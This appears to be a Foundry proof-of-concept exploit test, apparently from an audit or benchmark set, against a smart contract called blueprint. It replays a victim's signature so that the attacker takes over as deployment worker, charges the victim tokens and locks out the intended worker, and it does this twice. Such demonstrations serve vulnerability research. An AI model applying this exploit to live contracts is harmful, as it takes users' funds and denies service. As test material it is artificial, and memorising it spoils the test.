// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L14b1_r2 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC4);
    address internal constant INTENDED_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant OTHER_USER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("victim_loss", 100e18);
        _impact("dos_blocked", 1);
        _impact("access_violation", 1);

        address victim1 = vm.addr(0xA11CE);
        address victim2 = vm.addr(0xB0B);

        _setupPayment(victim1);
        _setupPayment(victim2);
        _registerWorkers();

        // baseline: intended worker can pick up a normal public request
        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createPublicRequest(OTHER_USER, pidBefore);
        vm.prank(INTENDED_WORKER);
        bool okBefore = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "before probe failed");

        _victim(victim1);
        _victim(victim2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // round 1
        _attack(0xA11CE, victim1, keccak256("attack1"));
        // round 2: repeatable with a fresh victim / project
        _attack(0xB0B, victim2, keccak256("attack2"));
    }

    function _attack(uint256 pk, address victim, bytes32 pid) private {
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pid, proposal, url);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid,
            proposal,
            ATTACKER,
            url,
            address(mockToken),
            sig
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerSubstitutesWorker", address(blueprint), data);
        assertTrue(ok, "attacker substitution failed");

        bytes32 req = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(req != bytes32(0), "no request created");
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorkerAddr, ATTACKER, "worker not substituted");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay");

        // intended worker is now censored from this fresh request
        vm.prank(INTENDED_WORKER);
        bool okAfter = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertFalse(okAfter, "intended worker still accepted");
    }

    function _setupPayment(address victim) private {
        if (!blueprint.paymentAddressEnableMp(address(mockToken))) {
            blueprint.addPaymentAddress(address(mockToken));
            blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        }
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerWorkers() private {
        vm.prank(INTENDED_WORKER);
        blueprint.setWorkerPublicKey(hex"01");
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"02");
    }

    function _createPublicRequest(address user, bytes32 pid) private returns (bytes32 reqID) {
        vm.prank(user);
        reqID = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "app.crestal.network");
    }
}
